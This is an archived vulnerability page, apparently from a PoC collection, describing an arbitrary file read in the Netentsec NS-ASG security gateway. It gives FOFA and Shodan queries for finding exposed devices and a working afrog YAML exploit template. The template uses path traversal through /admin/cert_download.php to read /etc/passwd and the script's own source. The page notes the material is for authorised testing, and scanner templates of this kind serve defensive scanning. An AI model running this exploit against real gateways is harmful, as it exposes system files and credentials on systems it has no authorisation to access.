---
title: 'ns-asg-file-read: NS ASG Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: netentsec
product: NS ASG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ns-asg-file-read.yaml
biupoc_url: https://poc.biu.life/ti/kR671uIDmwTjGTDOsm39xIETpH9BJt4h8pYCVNCHdwu41fULAV3c9fmZHE-FvO6AdtZYhhc5Sfq5APUTVkg5Bes
references:
- https://zhuanlan.zhihu.com/p/368054963
- https://github.com/tzwlhack/Vulnerability/blob/main/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A5%87%E5%AE%89%E4%BF%A1-%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-cert_download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ns-asg-file-read.yaml
- https://cve.imfht.com/poc_detail/ecace929e7b64fc7c4bcf7c4bd940779af5d2b19
- https://github.com/L1OudFd8cl09/CVE/issues/3
- https://github.com/chaitin/xray/issues/1568
---

# ns-asg-file-read: NS ASG Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kR671uIDmwTjGTDOsm39xIETpH9BJt4h8pYCVNCHdwu41fULAV3c9fmZHE-FvO6AdtZYhhc5Sfq5APUTVkg5Bes) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NS ASG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="网康科技-NS-ASG安全网关"shodan: http.title:“NS-ASG”

## PoC

```yaml
id: ns-asg-file-read

info:
  name: NS ASG Arbitrary File Read
  author: pikpikcu,ritikchaddha
  severity: high
  description: |-
    fofa: app="网康科技-NS-ASG安全网关"
    shodan: http.title:“NS-ASG”
  reference:
    - https://zhuanlan.zhihu.com/p/368054963
    - http://wiki.xypbk.com/Web安全/网康%20NS-ASG安全网关/网康%20NS-ASG安全网关%20任意文件读取漏洞.md
  tags: netentsec,rce,网康
  created: 2025/03/19

rules:
  r0:
    request:
      method: GET
      path: /admin/cert_download.php?file=pqpqpqpq.txt&certfile=../../../../../../../../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /admin/cert_download.php?file=pqpqpqpq.txt&certfile=cert_download.php
    expression: response.status == 200 && response.body.bcontains(b"$certfile") && response.body.bcontains(b"application/pdf")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_ns-asg-file-read-ns-asg-arbitrary-file-read.yaml`](../../pocs/2025/2025_ns-asg-file-read-ns-asg-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ns-asg-file-read.yaml
- https://zhuanlan.zhihu.com/p/368054963
- https://github.com/tzwlhack/Vulnerability/blob/main/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A5%87%E5%AE%89%E4%BF%A1-%E7%BD%91%E5%BA%B7-NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-cert_download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ns-asg-file-read.yaml
- https://cve.imfht.com/poc_detail/ecace929e7b64fc7c4bcf7c4bd940779af5d2b19
- https://github.com/L1OudFd8cl09/CVE/issues/3
- https://github.com/chaitin/xray/issues/1568
